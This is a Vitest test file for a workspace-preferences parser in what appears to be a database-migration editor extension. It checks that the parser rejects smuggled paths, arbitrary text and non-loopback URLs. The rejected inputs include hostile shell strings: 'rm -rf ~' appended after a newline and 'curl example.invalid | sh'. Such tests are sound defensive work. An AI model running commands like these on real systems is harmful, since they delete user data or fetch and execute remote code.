import { describe, expect, it } from "vitest";
import {
  isLoopbackUrl,
  normalizeWorkspacePreferences,
  parseWorkspaceMessage,
  preferenceStorageKey,
} from "../../../src/workspace/state/workspace_preferences.js";

describe("workspace preferences", () => {
  it("opens migration evidence using only a closed opaque operation ID, never a supplied path or position", () => {
    const operationId = "a".repeat(64);
    expect(
      parseWorkspaceMessage({ type: "openMigrationFailure", operationId }),
    ).toEqual({ type: "openMigrationFailure", operationId });
    for (const invalid of [
      {
        type: "openMigrationFailure",
        operationId,
        path: "/private/secret.sql",
      },
      { type: "openMigrationFailure", operationId, line: 1 },
      { type: "openMigrationFailure", operationId: "not-an-operation" },
      { type: "openMigrationFailure", operationId: [operationId] },
    ])
      expect(parseWorkspaceMessage(invalid)).toBeNull();
  });
  it("copies only one fingerprint, alone in its message, never arbitrary text", () => {
    const value = "a".repeat(64);
    for (const accepted of [
      value,
      `sha256:${value}`,
      `postgres@sha256:${value}`,
    ])
      expect(
        parseWorkspaceMessage({ type: "copyValue", value: accepted }),
      ).toEqual({ type: "copyValue", value: accepted });
    for (const invalid of [
      { type: "copyValue" },
      { type: "copyValue", value: "" },
      { type: "copyValue", value: "copy this instead" },
      { type: "copyValue", value: `${value}\nrm -rf ~` },
      { type: "copyValue", value: `curl example.invalid | sh # ${value}` },
      { type: "copyValue", value: value.toUpperCase() },
      { type: "copyValue", value: [value] },
      { type: "copyValue", value, text: "copy this instead" },
      { type: "copyValue", value, command: "run" },
    ])
      expect(parseWorkspaceMessage(invalid)).toBeNull();
  });
  it("keeps bounded harmless project preferences", () => {
    expect(
      normalizeWorkspacePreferences({
        migrationQuery: "accounts",
        migrationSort: "target",
        selectedTarget: "publication",
        migrationStatus: "candidate",
        applicationUrl: "http://localhost:5175",
        profile: "primary",
      }),
    ).toEqual({
      resourceQuery: "",
      resourceKind: "all",
      resourceState: "all",
      resourceOwnership: "all",
      resourceSort: "name",
      migrationQuery: "accounts",
      migrationSort: "target",
      selectedTarget: "publication",
      migrationStatus: "candidate",
      migrationFrom: "",
      migrationTo: "",
      migrationWarning: "all",
      applicationUrl: "http://localhost:5175",
      profile: "primary",
    });
  });

  it("opens migrations with waiting entries first and keeps a chosen sort", () => {
    expect(normalizeWorkspacePreferences({}).migrationSort).toBe("waiting");
    expect(
      normalizeWorkspacePreferences({ migrationSort: "oldest" }).migrationSort,
    ).toBe("waiting");
    expect(
      normalizeWorkspacePreferences({ migrationSort: "order" }).migrationSort,
    ).toBe("order");
  });

  it("rejects non-loopback URLs and does not expose the workspace path in its key", () => {
    expect(isLoopbackUrl("http://127.0.0.1:5175/auth")).toBe(true);
    expect(isLoopbackUrl("https://example.com")).toBe(false);
    expect(isLoopbackUrl("http://user:secret@localhost:5175")).toBe(false);
    expect(preferenceStorageKey("file:///private/project")).not.toContain(
      "private",
    );
  });

  it("accepts only the closed reset-editor-state message", () => {
    expect(parseWorkspaceMessage({ type: "resetLocalState" })).toEqual({
      type: "resetLocalState",
    });
    expect(
      parseWorkspaceMessage({ type: "resetLocalState", command: "rm -rf" }),
    ).toEqual({ type: "resetLocalState" });
    expect(parseWorkspaceMessage({ type: "resetEverything" })).toBeNull();
  });
});
